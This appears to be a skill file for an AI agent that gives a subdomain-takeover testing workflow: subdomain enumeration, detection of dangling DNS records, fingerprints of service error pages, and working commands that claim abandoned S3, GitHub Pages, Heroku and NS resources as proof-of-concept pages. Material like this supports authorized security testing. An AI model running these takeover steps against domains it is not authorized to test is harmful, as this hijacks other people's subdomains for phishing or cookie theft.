---
name: subdomain-takeover
description: "Detect and verify dangling DNS records that point to decommissioned third-party services, enabling an attacker to claim the resource and serve arbitrary content under the target's domain. Use when checking for dangling DNS records, subdomain takeover vulnerabilities, or decommissioned third-party service claims."
---

# Subdomain Takeover Testing

## Purpose

Subdomain takeover occurs when a DNS record (usually a CNAME) points to an
external service that has been deprovisioned. An attacker can register that
resource on the hosting provider, gaining full control of content served
under the victim's subdomain. This enables phishing, cookie theft (if
scoped to the parent domain), and reputation damage.

This skill covers the complete lifecycle: discovery, fingerprinting,
verification, exploitation (PoC), and reporting. It also addresses less
common vectors such as NS delegation and MX record takeover.

All activities require **written authorization** from the asset owner.

## Prerequisites

| Requirement | Notes |
|---|---|
| **amass** >= 4.0 | `go install github.com/owasp-amass/amass/v4/...@master` |
| **subfinder** >= 2.6 | `go install github.com/projectdiscovery/subfinder/v2/cmd/subfinder@latest` |
| **httpx** >= 1.3 | `go install github.com/projectdiscovery/httpx/cmd/httpx@latest` |
| **nuclei** >= 3.0 | `go install github.com/projectdiscovery/nuclei/v3/cmd/nuclei@latest` |
| **subjack** | `go install github.com/haccer/subjack@latest` |
| **dig** / **host** | System DNS utilities (`dnsutils` package) |
| **curl** / **wget** | HTTP probing |
| **can-i-take-over-xyz** | Reference repo: `github.com/EdOverflow/can-i-take-over-xyz` |
| API keys (optional) | Shodan, SecurityTrails, VirusTotal, Censys for passive enum |

## Core Workflow

### Phase 1 -- Subdomain Enumeration

Collect as many subdomains as possible from passive and active sources.

```bash
# Passive enumeration with subfinder
subfinder -d target.com -all -o subdomains_subfinder.txt

# Amass passive enumeration
amass enum -passive -d target.com -o subdomains_amass.txt

# Amass active enumeration (DNS brute-force + zone transfers)
amass enum -active -brute -d target.com -o subdomains_amass_active.txt

# Certificate Transparency logs
curl -s "https://crt.sh/?q=%25.target.com&output=json" | \
  python3 -c "
import json,sys
data=json.load(sys.stdin)
names=set()
for e in data:
    for n in e.get('name_value','').split('\n'):
        n=n.strip().lstrip('*.')
        if n: names.add(n)
for n in sorted(names): print(n)
" > subdomains_crt.txt

# Merge and deduplicate
cat subdomains_*.txt | sort -u > all_subdomains.txt
wc -l all_subdomains.txt
```

### Phase 2 -- DNS Record Analysis (Find Dangling Records)

```bash
# Resolve CNAME records for every subdomain
while read sub; do
  cname=$(dig +short CNAME "$sub" | head -1)
  if [ -n "$cname" ]; then
    echo "$sub -> $cname"
  fi
done < all_subdomains.txt | tee cname_records.txt

# Identify CNAMEs pointing to known service providers
grep -iE "(amazonaws\.com|azurewebsites\.net|cloudfront\.net|github\.io|\
herokuapp\.com|fastly\.net|shopify\.com|tumblr\.com|wordpress\.com|\
pantheon\.io|netlify\.app|fly\.dev|surge\.sh|bitbucket\.io|ghost\.io|\
helpjuice\.com|helpscoutdocs\.com|feedpress\.me|freshdesk\.com|\
zendesk\.com|readme\.io|smugmug\.com|cargocollective\.com|\
statuspage\.io|teamwork\.com|unbounce\.com|ghost\.org)" cname_records.txt \
  | tee provider_cnames.txt

# Check NS delegation records
while read sub; do
  ns=$(dig +short NS "$sub" | head -1)
  if [ -n "$ns" ]; then
    # Check if NS target resolves
    ns_ip=$(dig +short A "$ns" | head -1)
    if [ -z "$ns_ip" ]; then
      echo "DANGLING NS: $sub -> $ns"
    fi
  fi
done < all_subdomains.txt | tee dangling_ns.txt

# Check MX records for takeover potential
while read sub; do
  mx=$(dig +short MX "$sub" | head -1)
  if [ -n "$mx" ]; then
    mx_host=$(echo "$mx" | awk '{print $2}')
    mx_ip=$(dig +short A "$mx_host" | head -1)
    if [ -z "$mx_ip" ]; then
      echo "DANGLING MX: $sub -> $mx_host"
    fi
  fi
done < all_subdomains.txt | tee dangling_mx.txt

# Bulk DNS resolution to find NXDOMAIN on CNAME targets
while read line; do
  sub=$(echo "$line" | cut -d' ' -f1)
  cname=$(echo "$line" | cut -d' ' -f3)
  result=$(dig +short A "$cname" 2>/dev/null)
  if [ -z "$result" ]; then
    echo "POTENTIAL TAKEOVER: $sub -> $cname (NXDOMAIN)"
  fi
done < cname_records.txt | tee potential_takeovers.txt
```

### Phase 3 -- HTTP Fingerprinting of Unclaimed Resources

Probe each candidate to match known service error fingerprints.

```bash
# Probe with httpx for status codes and response bodies
cat all_subdomains.txt | httpx -silent -status-code -title -content-length \
  -follow-redirects -o httpx_results.txt

# Extract error signatures with curl
while read sub; do
  body=$(curl -sk --max-time 10 "https://$sub" 2>/dev/null)
  echo "=== $sub ==="

  # AWS S3
  echo "$body" | grep -qi "NoSuchBucket" && echo "  [S3] NoSuchBucket"

  # GitHub Pages
  echo "$body" | grep -qi "There isn't a GitHub Pages site here" && \
    echo "  [GitHub Pages] No site"

  # Heroku
  echo "$body" | grep -qi "no-such-app\|there is no app configured" && \
    echo "  [Heroku] No such app"

  # Azure
  echo "$body" | grep -qi "404 Web Site not found" && \
    echo "  [Azure] Web site not found"

  # Fastly
  echo "$body" | grep -qi "Fastly error: unknown domain" && \
    echo "  [Fastly] Unknown domain"

  # Shopify
  echo "$body" | grep -qi "Sorry, this shop is currently unavailable" && \
    echo "  [Shopify] Shop unavailable"

  # Tumblr
  echo "$body" | grep -qi "There's nothing here\.\|Whatever you were looking for" && \
    echo "  [Tumblr] No blog"

  # Pantheon
  echo "$body" | grep -qi "404 error unknown site" && \
    echo "  [Pantheon] Unknown site"

  # Fly.io
  echo "$body" | grep -qi "fly.io" && echo "$body" | grep -qi "not found" && \
    echo "  [Fly.io] Not found"

  # Netlify
  echo "$body" | grep -qi "Not Found - Request ID" && \
    echo "  [Netlify] Not found"

  # Surge.sh
  echo "$body" | grep -qi "project not found" && \
    echo "  [Surge] Project not found"

  # WordPress.com
  echo "$body" | grep -qi "Do you want to register" && \
    echo "  [WordPress] Domain available"

  # Ghost
  echo "$body" | grep -qi "ghost.org" && echo "$body" | grep -qi "not found" && \
    echo "  [Ghost] Not configured"

done < potential_takeovers.txt | tee fingerprint_results.txt
```

### Phase 4 -- Automated Detection with Tooling

```bash
# subjack -- fast CNAME takeover checker
subjack -w all_subdomains.txt -t 50 -timeout 30 -o subjack_results.txt -ssl

# nuclei with takeover detection templates
nuclei -l all_subdomains.txt \
  -t ~/nuclei-templates/http/takeovers/ \
  -o nuclei_takeover_results.txt

# Update nuclei templates first
nuclei -update-templates

# nuclei with specific tags
nuclei -l all_subdomains.txt -tags takeover -o takeover_findings.txt

# Combined pipeline: subfinder -> httpx -> nuclei
subfinder -d target.com -silent | \
  httpx -silent | \
  nuclei -tags takeover -o pipeline_results.txt

# Mass scan pipeline with amass
amass enum -passive -d target.com | \
  httpx -silent -follow-redirects | \
  nuclei -t ~/nuclei-templates/http/takeovers/ -o mass_results.txt
```

### Phase 5 -- Manual Verification

Before reporting, manually verify each candidate.

```bash
# Step 1: Confirm the CNAME still exists
dig +short CNAME blog.target.com
# Expected output: something.herokuapp.com.

# Step 2: Confirm the CNAME target does not resolve or returns error
dig +short A something.herokuapp.com
# Expected: empty (NXDOMAIN) or error

curl -sk https://blog.target.com
# Expected: service-specific error page

# Step 3: Check if you can register the resource
# For Heroku:
#   heroku create something   (if name is available)
# For S3:
#   aws s3 mb s3://something  (if bucket name unclaimed)
# For GitHub Pages:
#   Create repo matching the expected pattern

# Step 4: For NS delegation takeover verification
dig NS vuln-sub.target.com
# If NS points to a service you can register (e.g., a cloud DNS provider),
# register it and create an A record to confirm control.

# Step 5: Verify with multiple DNS resolvers to rule out propagation delay
for resolver in 8.8.8.8 1.1.1.1 9.9.9.9; do
  echo "--- $resolver ---"
  dig @$resolver +short CNAME blog.target.com
  dig @$resolver +short A blog.target.com
done
```

### Phase 6 -- Exploitation and PoC Creation

Create a minimal proof of concept to demonstrate impact. Do NOT host
malicious content; a simple text page is sufficient.

```bash
# PoC for S3 bucket takeover
aws s3 mb s3://TARGET-BUCKET-NAME --region us-east-1
echo "<html><body><h1>Subdomain Takeover PoC - Authorized Test</h1>\
<p>This page is served from a resource claimed during an authorized \
penetration test.</p></body></html>" > /tmp/poc.html
aws s3 cp /tmp/poc.html s3://TARGET-BUCKET-NAME/index.html
aws s3 website s3://TARGET-BUCKET-NAME --index-document index.html

# PoC for GitHub Pages takeover
# 1. Create a new GitHub repo named to match the CNAME target
# 2. Add a CNAME file with the subdomain
echo "blog.target.com" > CNAME
# 3. Add index.html
echo "<h1>Subdomain Takeover PoC</h1>" > index.html
# 4. Push and enable GitHub Pages in repo settings

# PoC for Heroku takeover
heroku create TARGET-APP-NAME
mkdir /tmp/heroku-poc && cd /tmp/heroku-poc
echo '<?php echo "<h1>Subdomain Takeover PoC</h1>"; ?>' > index.php
echo '{}' > composer.json
git init && git add . && git commit -m "poc"
heroku git:remote -a TARGET-APP-NAME
git push heroku main
heroku domains:add blog.target.com

# Verify the takeover
curl -sk https://blog.target.com
# Should show your PoC page

# IMPORTANT: Document with screenshots, then immediately tear down
aws s3 rb s3://TARGET-BUCKET-NAME --force    # S3 cleanup
heroku apps:destroy TARGET-APP-NAME --confirm TARGET-APP-NAME  # Heroku cleanup
```

### Phase 7 -- Risk Assessment and Reporting

```bash
# Determine cookie scope impact
# If parent domain sets cookies with Domain=.target.com,
# a taken-over subdomain can read/write those cookies
curl -sI https://target.com | grep -i "set-cookie"

# Check if subdomain is in CSP whitelist of main domain
curl -sI https://target.com | grep -i "content-security-policy" \
  | grep -i "blog.target.com"

# Check SPF/DMARC for email spoofing impact (MX takeover)
dig +short TXT target.com | grep spf
dig +short TXT _dmarc.target.com

# Check if subdomain appears in any OAuth redirect URIs
# (manual review of application OAuth configurations)
```

## Quick Reference

| Service | Error Fingerprint | Takeover Method |
|---|---|---|
| AWS S3 | `NoSuchBucket` | `aws s3 mb s3://BUCKET` |
| GitHub Pages | `There isn't a GitHub Pages site here` | Create repo + CNAME file |
| Heroku | `No such app` / `no-such-app` | `heroku create APP` + `heroku domains:add` |
| Azure Web Apps | `404 Web Site not found` | Create App Service with matching name |
| Fastly | `Fastly error: unknown domain` | Add domain in Fastly dashboard |
| Shopify | `Sorry, this shop is currently unavailable` | Register shop + add custom domain |
| Tumblr | `There's nothing here` | Create blog + set custom domain |
| Pantheon | `404 error unknown site` | Create site + add domain |
| Fly.io | App not found | `fly launch` + `fly certs add` |
| Netlify | `Not Found - Request ID` | Create site + add custom domain |
| Surge.sh | `project not found` | `surge /path --domain sub.target.com` |
| WordPress.com | `Do you want to register` | Register site + map domain |
| Ghost | Site not configured | Create Ghost site + custom domain |
| NS delegation | NXDOMAIN on NS target | Register NS hostname at provider |
| MX record | NXDOMAIN on MX target | Claim mail service + receive email |

## Recommended Tools

| Tool | Purpose | Install |
|------|---------|---------|
| **subzy** | Subdomain takeover via fingerprints | `go install github.com/PentestPad/subzy@latest` |
| **dnsReaper** | DNS-based takeover detection | `pip3 install dnsreaper` |

> See `/skills/00-tools-reference/SKILL.md` for full tool documentation.

## Constraints and Limitations

1. **Service-specific availability** -- Not all services allow arbitrary resource name registration. S3 bucket names are globally unique and may already be taken by someone else.
2. **Propagation delays** -- DNS changes take time. A CNAME that appears dangling may resolve again within minutes. Verify over multiple hours and resolvers.
3. **Wildcard DNS** -- Some organizations use wildcard records (`*.target.com -> X`). These can produce false positives because every subdomain resolves, even non-existent ones. Check if the parent zone has a wildcard: `dig +short A random12345.target.com`.
4. **CDN false positives** -- A Fastly or CloudFront "unknown domain" error may appear temporarily during CDN reconfiguration, not an actual takeover opportunity.
5. **Scope limitations** -- Claiming a resource on a third-party service may violate that provider's ToS even during an authorized pentest of the DNS owner. Confirm with legal counsel.
6. **Edge cases with hosted zones** -- AWS Route 53 hosted zones tied to deleted S3 buckets or Elastic Beanstalk environments are exploitable only if the hosted zone itself was not deleted.
7. **Nuclei template currency** -- Takeover templates become outdated as services change their error pages. Always cross-reference with the can-i-take-over-xyz repository for current fingerprints.

## Examples

### Example 1 -- End-to-End S3 Bucket Takeover Discovery

```bash
# Enumerate subdomains
subfinder -d example.com -silent > subs.txt

# Find CNAME records
while read s; do
  c=$(dig +short CNAME "$s" | head -1)
  [ -n "$c" ] && echo "$s $c"
done < subs.txt > cnames.txt

# Filter for S3
grep "s3" cnames.txt
# Output: assets.example.com assets.example.com.s3.amazonaws.com.

# Probe
curl -s http://assets.example.com
# Output: <Code>NoSuchBucket</Code><BucketName>assets.example.com</BucketName>

# Verify bucket is available
aws s3 ls s3://assets.example.com 2>&1
# Output: An error occurred (NoSuchBucket)

# Claim (authorized test only)
aws s3 mb s3://assets.example.com --region us-east-1
echo "<h1>PoC</h1>" | aws s3 cp - s3://assets.example.com/index.html \
  --content-type text/html --acl public-read
aws s3 website s3://assets.example.com --index-document index.html

# Confirm
curl -s http://assets.example.com
# Output: <h1>PoC</h1>

# Cleanup
aws s3 rb s3://assets.example.com --force
```

### Example 2 -- Automated Mass Scan Pipeline

```bash
#!/bin/bash
# Full pipeline: enumerate -> resolve -> fingerprint -> detect
DOMAIN="$1"
OUTDIR="/tmp/takeover-$DOMAIN"
mkdir -p "$OUTDIR"

echo "[*] Enumerating subdomains..."
subfinder -d "$DOMAIN" -silent -o "$OUTDIR/subs.txt"
amass enum -passive -d "$DOMAIN" >> "$OUTDIR/subs.txt"
sort -u "$OUTDIR/subs.txt" -o "$OUTDIR/subs.txt"
echo "[*] Found $(wc -l < "$OUTDIR/subs.txt") unique subdomains"

echo "[*] Probing live hosts..."
cat "$OUTDIR/subs.txt" | httpx -silent -o "$OUTDIR/live.txt"

echo "[*] Running nuclei takeover templates..."
nuclei -l "$OUTDIR/live.txt" -tags takeover \
  -o "$OUTDIR/nuclei_findings.txt" -silent

echo "[*] Running subjack..."
subjack -w "$OUTDIR/subs.txt" -t 50 -timeout 30 \
  -o "$OUTDIR/subjack_findings.txt" -ssl

echo "[*] Results:"
cat "$OUTDIR/nuclei_findings.txt" "$OUTDIR/subjack_findings.txt" 2>/dev/null \
  | sort -u
```

### Example 3 -- NS Delegation Takeover

```bash
# Discover NS records for subdomains
dig NS dev.target.com +short
# Output: ns1.deadprovider.com.  ns2.deadprovider.com.

# Verify NS target is unclaimed
dig A ns1.deadprovider.com +short
# Output: (empty - NXDOMAIN)

# If the provider allows registration of ns1.deadprovider.com,
# register it and configure a DNS zone for dev.target.com:
#   A dev.target.com -> YOUR_IP
#   TXT dev.target.com -> "subdomain takeover PoC"

# Verify
dig @8.8.8.8 A dev.target.com +short
# Should return YOUR_IP after propagation

# Impact: full control of all records under dev.target.com
```

## Troubleshooting

| Symptom | Cause | Fix |
|---|---|---|
| subfinder returns zero results | Missing API keys | Configure `~/.config/subfinder/provider-config.yaml` with API keys |
| subjack reports no findings | Outdated fingerprints | Update subjack fingerprint file; cross-check manually |
| CNAME exists but service shows valid page | Resource was reclaimed legitimately | Not vulnerable -- remove from candidate list |
| nuclei takeover templates missing | Templates not updated | Run `nuclei -update-templates` |
| `dig CNAME` returns empty | Record is A/AAAA, not CNAME | Check A record target instead; some services use A records |
| httpx timeouts | DNS or network issues | Increase timeout: `httpx -timeout 30` |
| S3 bucket claim fails "BucketAlreadyExists" | Someone else owns it | Not exploitable by you; still report the dangling CNAME |
| False positive on wildcard domain | `*.domain` catches all subs | Test with `dig random-nonexistent.domain` to detect wildcard |
| Heroku app name taken | Common name collision | Heroku takeover not possible if name is claimed |
| curl returns CloudFront error | CNAME to deleted CF distribution | Verify with `aws cloudfront list-distributions`; may require same AWS account |
